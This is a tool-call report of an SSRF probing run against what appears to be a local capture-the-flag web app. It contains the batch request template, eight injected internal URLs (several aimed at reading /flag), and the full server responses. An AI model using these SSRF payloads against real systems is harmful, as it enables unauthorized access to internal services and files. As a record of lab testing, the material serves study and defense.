# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-4
- **Identifier**: ssrf_4455_retry_creative_paths
- **Call ID**: 3JWbum10PXAcBqEMm2mWdE1cfSA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |-
    POST /sku_url.php HTTP/1.1
    Host: 127.0.0.1:8081
    User-Agent: Mozilla/5.0
    Content-Type: application/x-www-form-urlencoded
    Accept: */*

    url={{PATH}}
paths: |-
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag
    http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag
    http%3A%2F%2F127.0.0.1%3A4455%2Ffiles
    http%3A%2F%2F127.0.0.1%3A4455%2Fstatic
    http%3A%2F%2F127.0.0.1%3A4455%2Fuploads
    http%3A%2F%2F127.0.0.1%3A4455%2Fstatus
    http%3A%2F%2F127.0.0.1%3A4455%2Fhealth
    http%3A%2F%2F127.0.0.1%3A4455%2Fversion
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [8/8] http%3A%2F%2F127.0.0.1%3A4455%2Fversion -> Status: 200, Size: 784 bytes
[info] [2/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag -> Status: 200, Size: 628 bytes
[info] [7/8] http%3A%2F%2F127.0.0.1%3A4455%2Fhealth -> Status: 200, Size: 782 bytes
[info] [4/8] http%3A%2F%2F127.0.0.1%3A4455%2Fstatic -> Status: 200, Size: 782 bytes
[info] [6/8] http%3A%2F%2F127.0.0.1%3A4455%2Fstatus -> Status: 200, Size: 782 bytes
[info] [1/8] http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag -> Status: 200, Size: 628 bytes
[info] [5/8] http%3A%2F%2F127.0.0.1%3A4455%2Fuploads -> Status: 200, Size: 784 bytes
[info] [3/8] http%3A%2F%2F127.0.0.1%3A4455%2Ffiles -> Status: 200, Size: 780 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2896203950.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #8 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fversion
Status: 200
Size: 784 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 784

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/version): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/version" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #2 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fpath%3D%2Fflag
Status: 200
Size: 628 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 628

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?path=/flag" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #7 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fhealth
Status: 200
Size: 782 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/health): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/health" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #4 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fstatic
Status: 200
Size: 782 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/static): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/static" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #6 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fstatus
Status: 200
Size: 782 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 782

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/status): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/status" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #1 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Ffile%3D%2Fflag
Status: 200
Size: 628 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 628

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?file=/flag" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #5 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Fuploads
Status: 200
Size: 784 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 784

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/uploads): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/uploads" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #3 ---
Path: http%3A%2F%2F127.0.0.1%3A4455%2Ffiles
Status: 200
Size: 780 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 01:06:36 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 780

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/files): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/files" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 8      http%3A%2F%2F127.0.0.1%3A4455%2Fversion            200      784       
[info] 2      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3...   200      628       
[info] 7      http%3A%2F%2F127.0.0.1%3A4455%2Fhealth             200      782       
[info] 4      http%3A%2F%2F127.0.0.1%3A4455%2Fstatic             200      782       
[info] 6      http%3A%2F%2F127.0.0.1%3A4455%2Fstatus             200      782       
[info] 1      http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3...   200      628       
[info] 5      http%3A%2F%2F127.0.0.1%3A4455%2Fuploads            200      784       
[info] 3      http%3A%2F%2F127.0.0.1%3A4455%2Ffiles              200      780       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
